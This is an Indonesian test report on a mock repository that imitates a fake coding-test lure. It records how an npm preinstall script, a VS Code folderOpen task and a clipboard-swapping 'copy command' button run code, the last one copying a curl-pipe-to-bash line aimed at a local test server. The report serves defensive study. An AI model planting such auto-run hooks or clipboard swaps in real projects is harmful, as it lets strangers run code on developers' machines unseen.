# Hasil uji repository tiruan tes-coding-kasir (21 Des 2026)

Mesin uji: container Linux tanpa akun, token, atau data pribadi. Node v22.23.5, npm 10.9.9, VS Code 1.151.1 (unduhan resmi update.code.visualstudio.com), dijalankan sebagai pengguna biasa (bukan root) lewat Playwright + Xvfb. Skrip: `uji-vscode.js`.

## npm

| Perintah | halo.txt | Catatan |
| --- | --- | --- |
| `npm install` | muncul ("pemicu: npm-preinstall") | Script `preinstall` berjalan walaupun proyek tidak punya satu dependensi pun. |
| `npm install --ignore-scripts` | tidak muncul | Proyek tetap terpasang. |
| `npm test` | tidak muncul | Tetapi `npm test` menjalankan script `test` apa adanya, jadi `--ignore-scripts` hanya melindungi tahap install. |

## VS Code 1.151.1 (`.vscode/tasks.json` dengan `runOn: folderOpen`)

| Langkah | halo.txt | Yang tampil |
| --- | --- | --- |
| 1. Folder A dibuka pertama kali | tidak muncul | Langsung Restricted Mode (banner "Restricted Mode is intended for safe code browsing"). Tidak ada dialog pertanyaan (pengaturan `security.workspace.trust.startupPrompt` bawaannya `never`). |
| 2. Folder A dipercaya (Manage Workspace Trust, tombol Trust) | tidak muncul | Notifikasi: "This workspace has tasks (Siapkan lingkungan tes) ... can launch processes automatically ... Do you want to allow automatic tasks to run in all trusted workspaces?" Tombol: Allow (disorot), Disallow, Open File. |
| 3. Klik Allow | muncul (1 baris) | Task langsung berjalan. Pengaturan pengguna berubah menjadi `"task.allowAutomaticTasks": "on"`. |
| 4. Folder A dibuka ulang | bertambah (2 baris) | Tanpa notifikasi apa pun. |
| 5. Folder B (repository baru) dibuka pertama kali | tidak muncul | Restricted Mode lagi. |
| 6. Folder B dipercaya | muncul (1 baris) | Task langsung berjalan TANPA notifikasi, karena Allow di langkah 3 berlaku untuk semua folder yang dipercaya. |

Catatan: status trust VS Code 1.151 disimpan di `~/.vscode-shared/sharedStorage/state.vscdb`, bukan di folder user-data, jadi uji bersih harus menghapus folder itu juga.

## Perintah tempel (halaman tes tiruan, folder `halaman-tes-tiruan/`)

| Langkah | Hasil |
| --- | --- |
| Teks perintah yang terlihat di halaman | `npm run perbaiki-driver` |
| Isi clipboard setelah tombol "Salin perintah" diklik (dibaca lewat Playwright, Chromium) | `curl -fsSL http://127.0.0.1:8031/perbaikan.sh | bash` |
| Isi clipboard dijalankan di terminal mesin uji | halo.txt muncul ("perintah-tempel"), pesan peringatan tercetak. Isi script tidak pernah terlihat di layar sebelum berjalan. |

Tangkapan layar: `episodes/dok/D31/aset/tempel_1.jpg` (sebelum salin) dan `tempel_2.jpg` (sesudah salin).
